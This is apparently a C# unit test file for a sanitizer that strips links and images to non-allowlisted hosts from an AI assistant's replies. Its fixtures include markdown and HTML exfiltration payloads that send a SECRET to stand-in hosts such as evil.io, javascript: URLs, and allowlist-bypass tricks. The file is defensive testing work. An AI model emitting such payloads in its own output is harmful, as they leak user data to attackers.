using System.Diagnostics;
using Microsoft.Extensions.Configuration;
using Microsoft.Extensions.DependencyInjection;
using Ryzhuk.Assistant.Core.Chat;
using Ryzhuk.Assistant.Core.Security.Egress;
using Xunit;

namespace Ryzhuk.Assistant.Tests;

/// <summary>SEC1-S4 (E4): links and images to hosts outside the allowlist are neutralised, deterministically, in every assistant text.</summary>
public sealed class EgressSanitizerTests
{
    // A link to evil.io that a renderer would follow: scheme or protocol-relative or www at a word boundary (glued to letters it is plain text).
    private static readonly System.Text.RegularExpressions.Regex LinkToEvil = new(@"(^|[^A-Za-z0-9.-])((?:[A-Za-z]+:)?//evil.io|www.evil.io)");

    private static EgressSanitizer Default() => new(new EgressOptions());

    private static EgressSanitizer Allowing(params string[] hosts) => new(new EgressOptions { AllowedHosts = hosts });

    [Fact]
    public void Image_to_unlisted_host_is_neutralised_without_query()
    {
        var output = Default().Sanitize("![x](https://evil.io/p/secret.png?d=SECRET)");

        Assert.Equal("[image removed: evil.io]", output);
        Assert.DoesNotContain("SECRET", output);
        Assert.DoesNotContain("/p/", output);
        Assert.DoesNotContain("?", output);
    }

    [Theory]
    [InlineData("see [docs](https://evil.io/a/b?k=SECRET) now", "see docs (link removed: evil.io) now")]
    [InlineData("[1]: https://evil.io/a/b?k=SECRET", "[link removed: evil.io]")]
    [InlineData("go <https://evil.io/a/b?k=SECRET> now", "go [link removed: evil.io] now")]
    [InlineData("go to https://evil.io/a/b?k=SECRET.", "go to [link removed: evil.io].")]
    [InlineData("load //evil.io/a/b?k=SECRET now", "load [link removed: evil.io] now")]
    [InlineData("open www.evil.io/a/b?k=SECRET please", "open [link removed: evil.io] please")]
    [InlineData("[x](javascript:alert(1))", "x [unsafe link removed]")]
    [InlineData("run javascript:alert(1) now", "run [unsafe link removed] now")]
    [InlineData("see data:text/html;base64,PHNjcmlwdD4 end", "see [unsafe link removed] end")]
    [InlineData("get ftp://evil.io/a/b?k=SECRET now", "get [link removed: evil.io] now")]
    public void Links_to_unlisted_hosts_are_neutralised(string input, string expected)
    {
        var output = Default().Sanitize(input);

        Assert.Equal(expected, output);
        Assert.DoesNotContain("SECRET", output);
    }

    [Theory]
    [InlineData("<img src=\"https://evil.io/p.png?d=SECRET\">", "[image removed: evil.io]")]
    [InlineData("<IMG SRC='https://evil.io/p.png?d=SECRET' alt=x>", "[image removed: evil.io]")]
    [InlineData("<img src=https://evil.io/p.png?d=SECRET>", "[image removed: evil.io]")]
    [InlineData("<a href=\"https://evil.io/x?d=SECRET\">hi</a>", "[link removed: evil.io]hi</a>")]
    [InlineData("<A HREF='https://evil.io/x?d=SECRET'>hi</A>", "[link removed: evil.io]hi</A>")]
    [InlineData("<iframe src=https://evil.io/x?d=SECRET></iframe>", "[link removed: evil.io]</iframe>")]
    [InlineData("<script src=\"//evil.io/x.js?d=SECRET\"></script>", "[link removed: evil.io]</script>")]
    [InlineData("<img src=\"&#104;ttps://evil.io/p.png?d=SECRET\">", "[image removed: evil.io]")]
    [InlineData("<img src=\"&#x68;ttps&colon;&sol;&sol;evil.io/p.png?d=SECRET\">", "[image removed: evil.io]")]
    [InlineData("<a href=\"jav&#97;script:alert(1)\">x</a>", "[unsafe link removed]x</a>")]
    [InlineData("<a title=\"a>b\" href=\"https://evil.io/x?d=SECRET\">x</a>", "[link removed: evil.io]x</a>")]
    public void Html_with_unlisted_host_is_neutralised(string input, string expected)
    {
        var output = Default().Sanitize(input);

        Assert.Equal(expected, output);
        Assert.DoesNotContain("SECRET", output);
    }

    [Theory]
    [InlineData("<a href=\"https://example.com/x?q=1\">hi</a>", "<a href=\"https://example.com/x?q=1\">hi</a>")]
    [InlineData("<img src=\"https://example.com/p.png?d=SECRET#frag\">", "<img src=\"https://example.com/p.png\">")]
    [InlineData("<iframe src=\"https://example.com/x\"></iframe>", "[link removed: example.com]</iframe>")]
    public void Html_with_allowed_host_keeps_only_anchors_and_strips_image_queries(string input, string expected) =>
        Assert.Equal(expected, Allowing("example.com").Sanitize(input));

    [Theory]
    [InlineData("https://example.com/a", true)]
    [InlineData("https://a.example.com/a", true)]
    [InlineData("http://EXAMPLE.com/a", true)]
    [InlineData("https://example.com:8443/a", true)]
    [InlineData("https://example.com./a", true)]
    [InlineData("https://evilexample.com/a", false)]
    [InlineData("https://example.com.evil.io/a", false)]
    [InlineData("https://example.com@evil.io/a", false)]
    [InlineData("https://example.com:443@evil.io/a", false)]
    [InlineData("https://evil.io/#@example.com", false)]
    [InlineData("https://93.184.216.34/a", false)]
    [InlineData("https://[::1]/a", false)]
    [InlineData("https://xn--exmple-cua.com/a", false)]
    [InlineData("https://exаmple.com/a", false)]
    [InlineData("ftp://example.com/a", false)]
    [InlineData("https://%65vil.io/a", false)]
    [InlineData("https://example.com\\@evil.io/a", false)]
    [InlineData("https:\\\\evil.io/a", false)]
    [InlineData("https:evil.io/a", false)]
    [InlineData("HTTPS:///evil.io/a", false)]
    [InlineData("http://", false)]
    public void Allowlist_matches_the_real_host_only(string url, bool allowed)
    {
        var input = $"[t]({url})";
        var output = Allowing("example.com").Sanitize(input);

        if (allowed)
        {
            Assert.Equal(input, output);
        }
        else
        {
            Assert.DoesNotContain(url, output);
            Assert.Contains("removed", output);
        }
    }

    [Fact]
    public void Ip_literal_is_allowed_only_when_listed_verbatim()
    {
        Assert.Contains("removed", Allowing("example.com").Sanitize("[t](https://127.0.0.1/a)"));
        Assert.Equal("[t](https://127.0.0.1/a)", Allowing("127.0.0.1").Sanitize("[t](https://127.0.0.1/a)"));
        Assert.Contains("removed", Allowing("127.0.0.1").Sanitize("[t](https://5.127.0.0.1/a)"));
    }

    [Fact]
    public void Allowed_image_loses_query_allowed_link_is_kept()
    {
        var sanitizer = Allowing("example.com");

        Assert.Equal("![a](https://example.com/x/y.png)", sanitizer.Sanitize("![a](https://example.com/x/y.png?q=SECRET#frag)"));
        Assert.Equal("![a](https://example.com/x/y.png)", sanitizer.Sanitize("![a](https://user:pw@example.com/x/y.png?q=SECRET)"));
        Assert.Equal("[a](https://example.com/x/y?q=1#frag)", sanitizer.Sanitize("[a](https://example.com/x/y?q=1#frag)"));
        Assert.Equal("see https://example.com/x?q=1 ok", sanitizer.Sanitize("see https://example.com/x?q=1 ok"));
    }

    [Fact]
    public void Reference_style_image_loses_query_even_for_an_allowed_host()
    {
        var output = Allowing("example.com").Sanitize("![pic][p]\n\n[p]: https://example.com/x.png?q=SECRET\n[l]: https://example.com/doc?q=1");

        Assert.DoesNotContain("SECRET", output);
        Assert.Contains("[p]: https://example.com/x.png", output);
        Assert.Contains("[l]: https://example.com/doc?q=1", output);
    }

    [Fact]
    public void Nested_image_inside_link_is_neutralised_on_both_levels()
    {
        var output = Default().Sanitize("[![a](https://evil.io/i.png?d=SECRET)](https://evil.io/l?d=SECRET)");

        Assert.DoesNotContain("SECRET", output);
        Assert.DoesNotContain("https://", output);
    }

    [Fact]
    public void Plain_text_and_empty_input_are_left_alone()
    {
        var sanitizer = Default();

        Assert.Equal("", sanitizer.Sanitize(null!));
        Assert.Equal("", sanitizer.Sanitize(""));
        Assert.Equal("  \n\t ", sanitizer.Sanitize("  \n\t "));
        Assert.Equal("Ciao, il file è a/b//c e il codice // commento. data: 5 righe; javascript: un linguaggio.", sanitizer.Sanitize("Ciao, il file è a/b//c e il codice // commento. data: 5 righe; javascript: un linguaggio."));
    }

    [Fact]
    public void Count_is_the_number_of_changed_elements()
    {
        var result = Default().SanitizeWithCount("a https://evil.io/x b ![i](https://evil.io/i.png) c [t](https://evil.io/l) d");

        Assert.Equal(3, result.Neutralised);
        Assert.Equal(0, Default().SanitizeWithCount("nothing here").Neutralised);
        Assert.Equal(0, Default().SanitizeWithCount(result.Text).Neutralised);
    }

    public static TheoryData<string> IdempotenceSamples() =>
    [
        "![x](https://evil.io/p.png?d=SECRET) [a](https://evil.io/a) <https://evil.io> www.evil.io/x //evil.io/y",
        "[1]: https://evil.io/a\n[2]: https://example.com/a?q=1\n![i][2] [t][1]",
        "<img src=\"https://evil.io/a\"> <a href='//evil.io'>x</a> <iframe src=javascript:alert(1)>",
        "[![a](https://evil.io/i.png)](https://evil.io/l) www.www.evil.io http://www.evil.io/x",
        "![a](https://example.com/x.png?q=S) <img src='https://example.com/y.png?q=S'> [x](www.example.com/y?z=1)",
        "![x](https://[::1]/p) [y](https://127.0.0.1/a) [z](/relative/path) [w](#anchor) [v](mailto:a@b.co)",
        "text <img src=\"&#104;ttps://evil.io\"> and `![x](https://evil.io/a)` end",
    ];

    [Theory]
    [MemberData(nameof(IdempotenceSamples))]
    public void Idempotent(string input)
    {
        var defaults = Default();
        foreach (var sanitizer in new[] { defaults, Allowing("example.com") })
        {
            var once = sanitizer.Sanitize(input);

            Assert.Equal(once, sanitizer.Sanitize(once));
        }
    }

    [Fact]
    public void Random_mixes_of_markup_stay_idempotent_and_never_leak_the_secret()
    {
        string[] pieces =
        [
            "![", "](", "[", "]", "(", ")", "<", ">", "<a href=", "<img src=", "\"", "'", " ", "\n", "https://evil.io/p?d=SECRET", "https://example.com/p?d=SECRET",
            "//evil.io/SECRET", "www.evil.io/?SECRET", "javascript:alert(1)", "[1]: ", "<img src=\"&#104;ttps://evil.io/?SECRET\">", "\\", "text", "<https://evil.io/?SECRET>", "![a][1]",
        ];
        var state = 20261017UL;
        int Next(int bound)
        {
            state = (state * 6364136223846793005UL) + 1442695040888963407UL;
            return (int)((state >> 33) % (ulong)bound);
        }

        var defaults = Default();
        foreach (var sanitizer in new[] { defaults, Allowing("example.com") })
        {
            for (var round = 0; round < 3_000; round++)
            {
                var input = string.Concat(Enumerable.Range(0, 1 + Next(13)).Select(_ => pieces[Next(pieces.Length)]));
                var once = sanitizer.SanitizeWithCount(input);

                Assert.Equal(once.Text, sanitizer.Sanitize(once.Text));
                Assert.True(once.Text.Length <= input.Length + (40 * once.Neutralised), input);
                // A glued allowed URL swallows what follows it (one token, one host), so the check is exact only when no allowed URL is in play.
                Assert.False(!input.Contains("example.com", StringComparison.Ordinal) && LinkToEvil.IsMatch(once.Text), $"{input} => {once.Text}");
                Assert.False(sanitizer == defaults && once.Text.Contains("d=SECRET", StringComparison.Ordinal), $"{input} => {once.Text}");
            }
        }
    }

    [Fact]
    public void Hostile_input_is_linear_and_never_throws()
    {
        var sanitizer = Default();
        var hostile = new[]
        {
            new string('a', 200_001),
            string.Concat(Enumerable.Repeat("![x](https://evil.io/a?d=S) ", 7_500)),
            string.Concat(Enumerable.Repeat("//a ", 50_000)),
            new string('[', 5_000) + "x" + new string(']', 5_000) + "(https://evil.io/a?d=S)",
            string.Concat(Enumerable.Repeat("![", 5_000)) + string.Concat(Enumerable.Repeat("](", 5_000)),
            "![x](https://evil.io/" + new string('a', 150_000) + "?d=SECRET)",
            "<a href=\"" + new string('x', 150_000),
            "![x](https://evil.io/‮\0a.png?d=SECRET) [y](java\0script:alert(1)) <img src=\"https://evil​.io/\u0001?d=SECRET\">",
            "![x](" + string.Concat(Enumerable.Repeat("(", 20_000)),
            string.Concat(Enumerable.Repeat("<a ", 60_000)),
        };

        var clock = Stopwatch.StartNew();
        foreach (var input in hostile)
        {
            var result = sanitizer.SanitizeWithCount(input);

            Assert.True(result.Text.Length <= input.Length + (40 * result.Neutralised), "output grew by more than 40 chars per neutralised element");
            Assert.DoesNotContain("SECRET", result.Text);
            Assert.Equal(result.Text, sanitizer.Sanitize(result.Text));
        }

        Assert.True(clock.Elapsed < TimeSpan.FromSeconds(10), $"took {clock.Elapsed}");
        Assert.Contains("removed", sanitizer.Sanitize(hostile[7]));
        Assert.DoesNotContain("?d", sanitizer.Sanitize(hostile[7]));
    }

    // FLAKE-LOAD: one wall-clock call of 200001 chars against a 2 s limit failed on a loaded machine (and paid the regex warm-up).
    // The guarantee is linear work, so the test measures how the sanitizer's own CPU work (ThreadWork: preemption is not counted)
    // grows from n to 4n chars, each size the minimum of interleaved runs after a warm-up: linear growth is about 4, quadratic 16.
    // The original absolute limit stays, on the best warm run's thread CPU time, so a slowdown that is linear still fails.
    private const int GrowthRuns = 5;
    private const double MaxGrowthForFourTimesTheInput = 10;
    private static readonly TimeSpan MaxCpuFor200001Chars = TimeSpan.FromSeconds(2);

    [Fact]
    public void Input_of_200001_chars_scales_linearly_with_its_length()
    {
        var sanitizer = Default();
        var quarter = string.Concat(Enumerable.Repeat("x https://evil.io/a?d=S ", 8_334 / 4));
        var input = string.Concat(Enumerable.Repeat("x https://evil.io/a?d=S ", 8_334));
        Assert.True(input.Length > 200_000);
        Assert.DoesNotContain("evil.io/a", sanitizer.Sanitize(quarter)); // warm-up: regex construction and JIT are not the work

        var bestQuarter = long.MaxValue;
        var bestFull = long.MaxValue;
        var bestFullCpu = TimeSpan.MaxValue;
        for (var run = 0; run < GrowthRuns; run++)
        {
            var start = ThreadWork.Now();
            sanitizer.Sanitize(quarter);
            bestQuarter = Math.Min(bestQuarter, ThreadWork.Now() - start);

            var cpuStart = ThreadWork.CpuTime();
            start = ThreadWork.Now();
            var output = sanitizer.Sanitize(input);
            bestFull = Math.Min(bestFull, ThreadWork.Now() - start);
            bestFullCpu = TimeSpan.FromTicks(Math.Min(bestFullCpu.Ticks, (ThreadWork.CpuTime() - cpuStart).Ticks));
            Assert.DoesNotContain("evil.io/a", output);
        }

        var growth = bestFull / (double)Math.Max(1, bestQuarter);
        Assert.True(growth < MaxGrowthForFourTimesTheInput, $"4x the input took {growth:F1}x the thread work ({bestQuarter} -> {bestFull})");
        Assert.True(bestFullCpu < MaxCpuFor200001Chars, $"{input.Length} chars took {bestFullCpu} of thread CPU time (best of {GrowthRuns})");
    }

    // SEC1-FIX1: a scheme-less host with a path, query or fragment is autolinked and previewed (Telegram), so it is judged like a "www." host.
    [Theory]
    [InlineData("attacker.tld/p?d=SECRET", "[link removed: attacker.tld]")]
    [InlineData("Attacker.TLD/x#frag", "[link removed: attacker.tld]")]
    [InlineData("see attacker.tld/p?d=1.", "see [link removed: attacker.tld].")]
    [InlineData("see (attacker.tld/p?d=SECRET) now", "see ([link removed: attacker.tld]) now")]
    [InlineData("go to a.b.attacker.tld?d=SECRET now", "go to [link removed: a.b.attacker.tld] now")]
    public void Scheme_less_domains_with_path_or_query_are_neutralised(string input, string expected)
    {
        var output = Default().Sanitize(input);

        Assert.DoesNotContain("SECRET", output, StringComparison.Ordinal);
        Assert.DoesNotContain("?", output, StringComparison.Ordinal);
        Assert.DoesNotContain("#", output, StringComparison.Ordinal);
        Assert.Equal(expected, output);
    }

    [Theory]
    [InlineData("file.md")]
    [InlineData("v1.2.3")]
    [InlineData("e.g. this")]
    [InlineData("example.com")]
    [InlineData("Did you open file.md? Yes, example.com.")]
    [InlineData("see docs/guide.md#top and ./notes.md?x and C:\\dir\\a.md/b")]
    [InlineData("write to me@mail.example.com/x please")]
    [InlineData("1.5kg/day and 3.5mg/ml")]
    public void Plain_dotted_tokens_without_path_or_query_are_not_mangled(string input)
    {
        var sanitizer = Default();

        Assert.Equal(input, sanitizer.Sanitize(input));
        Assert.Equal(0, sanitizer.SanitizeWithCount(input).Neutralised);
    }

    [Theory]
    [InlineData("ok.com/p?x=1")]
    [InlineData("see Ok.com/p?x=1 and sub.ok.com/a#b.")]
    public void Scheme_less_domain_on_the_allowlist_is_kept(string input) =>
        Assert.Equal(input, Allowing("ok.com").Sanitize(input));

    [Fact]
    public void Scheme_less_domain_neutralisation_is_idempotent()
    {
        var once = Default().Sanitize("a attacker.tld/p?d=SECRET b");

        Assert.Equal(once, Default().Sanitize(once));
    }

    [Fact]
    public void Di_defaults_and_configuration()
    {
        Assert.Empty(new EgressOptions().AllowedHosts);
        Assert.Equal("Security:Egress", EgressOptions.Section);

        var services = new ServiceCollection();
        services.AddRyzhukChat(new ConfigurationBuilder().Build());
        using var defaults = services.BuildServiceProvider();
        var production = defaults.GetRequiredService<EgressSanitizer>();
        Assert.Same(production, defaults.GetRequiredService<EgressSanitizer>());
        Assert.Equal("[link removed: example.com]", production.Sanitize("https://example.com/a"));

        var configured = new ServiceCollection();
        configured.AddRyzhukChat(new ConfigurationBuilder().AddInMemoryCollection(new Dictionary<string, string?> { ["Security:Egress:AllowedHosts:0"] = "example.com" }).Build());
        using var provider = configured.BuildServiceProvider();
        Assert.Equal("https://example.com/a", provider.GetRequiredService<EgressSanitizer>().Sanitize("https://example.com/a"));
        Assert.Equal("[link removed: evil.io]", provider.GetRequiredService<EgressSanitizer>().Sanitize("https://evil.io/a"));
    }
}
